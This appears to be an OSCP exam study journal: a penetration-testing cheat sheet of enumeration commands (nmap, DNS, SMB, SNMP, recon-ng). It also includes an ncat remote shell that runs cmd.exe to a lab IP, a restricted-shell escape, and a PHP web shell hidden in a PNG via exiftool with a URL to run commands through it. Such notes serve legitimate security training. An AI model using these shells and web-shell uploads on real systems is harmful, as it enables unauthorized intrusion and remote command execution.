# OSCP Journal

## General

Check if a service is running
```bash
root@kali:~# netstat -antp | grep sshd
```

Pull out hyperlinks from within a webpage:
```bash
grep "href=" index.html | cut -d "/" -f 3 | grep "\." | cut -d '"' -f 1 | sort -u
```

Output it to a file:
```bash
cat index.html | grep -o 'http://[^"]*' | cut -d "/" -f 3 | sort -u > list.txt
`for url in $(cat list.txt); do host $url; done
```

Bash-loop one-liner: (Add an '&' at the end of the line to background each loop to speed it up)
```bash
for targets in $(echo x.x.x.{0..255} | tr ' ' '\n'); do ping -c 2 $targets; done
```

Basic python loop:
```python
#!/usr/bin/python
import subprocess

target_range = "10.11.1."

for x in range(1,254):
	address_list = target_range + str(x)
	res = subprocess.call(['ping', '-c', '1', address_list])
	
	print address_list
```

### Ncat

Connect:
```bash
ncat -nve cmd.exe 10.11.0.37 444 --ssl 
```

Listen:
```bash
ncat -vl 444 --ssl  
```

Restrict IP connection
```bash
ncat --exec cmd.exe --allow x.x.x.x -vln 444 --ssl  
```

### Wireshark/tcpdump

Display filter:
```
tcp.port == 110
```

Filter traffic on a specific port
```
tcpdump -i <int> -n port 110
```

```
tcpdump -i tap0 -nn

-n     Don’t convert host addresses to names.  This can be used to avoid DNS lookups.
-nn    Don’t convert protocol and port numbers etc. to names either.
```

### Google-Fu

```
site:website.com
inurl:website.com "admin"
site:website.com filetype:docx
```

### HTTP Common codes

```
200 OK
300 Multiple Choices
301 Moved Permanently
302 Found
304 Not Modified
307 Temporary Redirect
400 Bad Request
401 Unauthorized
403 Forbidden
404 Not Found
410 Gone
500 Internal Server Error
501 Not Implemented
503 Service Unavailable
550 Permission denied
```

### FTP

Connect in passive mode:
```
ftp -p <ip>
```
Change to binary mode when uploading/downloading files.
If this isn't done, files move in ascii mode, which can cause issues with corrupting the files.
```
binary
```
Upload a file:
```
put <file>
```
Download a file:
```
mget <file>
```

Some things to remember:
* FTP may only accept certain file types
* May only access certain file sizes


Restricted shell/rshell escape:
```bash
$ BASH_CMDS[a]=/bin/sh;a 
$ /bin/bash
$ export PATH=$PATH:/bin/
$ export PATH=$PATH:/usr/bin
```

Remove the 'windows' carriage-return value ^M from a Linux script using vi:
```bash
:e ++ff=dos 
:set ff=unix 
:wq 
```

## Enumeration

### Email Harvester

```bash
root@kali:~# theharvester -d website.com -b google >google.txt
```

### whois

```bash
root@kali:~# whois website.com
```

Reverse lookups:
```bash
root@kali:~# whois x.x.x.x
```

### Recon-ng

```bash
root@kali:~# recon-ng
[recon-ng][default] > use recon/domains-contacts/whois_pocs
[recon-ng][default][whois_pocs] > show options
[recon-ng][default][whois_pocs] > set SOURCE website.com
[recon-ng][default][whois_pocs] > run
```

Search for vulnerabilties:
```bash
use recon/domains-vulnerabilities/....
```

### DNS

**host**

```bash
root@kali:~# host -t mx website.com
root@kali:~# host -t ns website.com
```

Check against subdomains from a list:
Create a list.txt full of names.

```bash
for ip in $(cat list.txt);do host $ip.website.com;done
```

**Zone transfer**

```bash
root@kali:~# host -l <domain name> <dns server address>
```

Clean it up:
```bash
root@kali:~# host -t ns website.com | cut -d " " -f 4
```

In windows, using nslookup:
```bash
nslookup
set type=any 
ls -d website.comt > dns.website.com 
exit 
```

**DNSRecon**

```bash
root@kali:~# dnsrecon -d website.com -t axfr
```

**DNSEnum**

```bash
root@kali:~# dnsenum website.me
```

### Port Scanning

nc connect/tcp scanning:
```bash
root@kali:~# nc -nvv -w 1 -z <ip> <port-range>
```

nc udp scanning
```bash
root@kali:~# nc -nv -u -z -w 1 <ip> <port-range>
```



**NMAP**

Ping scan and output to a grepable file
```bash
root@kali:~# nmap -sn -oG <filename.txt> <ip or range>
```

Cleanup results:
```bash
root@kali:~# grep Up <filename.txt> | cut -d " " -f 2 > <final-filename.txt>
```

Perform a quick service discovery on a list of IPs and output to another list against top 10 ports
```bash
root@kali:~# nmap -v -sV --top-ports=10 -iL <inputfilename.txt> -oG <outputfilename.txt>
```

Quick web sweep:
```bash
root@kali:~# nmap -p 80 <iprange>
```

OS Fingerprint:
```bash
root@kali:~# nmap -O <ip>
```

Sometimes if a host is UP but reports down. Add --disable-arp-ping:
```bash
nmap -v -p 445 --script=smb-vuln-* --script-args=unsafe-1 <ip> **--disable-arp-ping**
```

Below scan performs OS detection, service enumeration, output to an xml-based file, use the default nmap style-sheet, provide nmap's reasoning and output in verbose mode. This scan can take some time, but provides a nice report that easy to view within a browser.

```bash
nmap -O -sV -T5 -oX /output/to/file --stylesheet=/usr/share/nmap/nmap.xsl --reason -vv <target ip/range/cidr>
```

### SMB Enumeration

Check for smb vuln:
```bash
nmap -v -p 139,445 --script=smb-vuln-* --script-args=unsafe=1 -iL <filename.txt>
```

Nmap SMB scripts:
```bash
root@kali:~# ls -l /usr/share/nmap/scripts/smb*
```

Nmap NSE safe options:
```bash
unsafe == 1: kinda-safe
unsafe == 2: very unsafe
unsafe == anything_else: very safe
```

nbtscan (NetBIOS scanner)
```bash
root@kali:~# nbtscan -f <filename.txt>
root@kali:~# nbtscan -r <ip/cidr>
```

Enum4linux bash-loop:
```bash
for targets in $(cat <filename.txt>); do enum4linux $targets; done
```

### SNMP Enum

Enumerating Windows Users:
```bash
root@kali:~# snmpwalk -c public -v1 <ip> 1.3.6.1.4.1.77.1.2.25
```
Enumerating Running Windows Processes:
```bash
root@kali:~# snmpwalk -c public -v1 <ip> 1.3.6.1.2.1.25.4.2.1.2
```
Enumerating Open TCP Ports:
```bash
root@kali:~# snmpwalk -c public -v1 <ip> 1.3.6.1.2.1.6.13.1.3
```
Enumerating Installed Software:
```bash
root@kali:~# snmpwalk -c public -v1 <ip> 1.3.6.1.2.1.25.6.3.1.2
```

## SHELLS:

PHP webshell into picture file
Create payload shell.php:
'''
<?php system($_GET['c']); ?>
'''

Inject into pic:
'''
exiftool "-comment<=shell.php" malicious.png
'''

Check/confirm payload is in the pic:
'''
strings malicious.png | grep system
'''

Once uploaded, execute with:
'''
1369904954.png/c.php?c=uname%20-a 
'''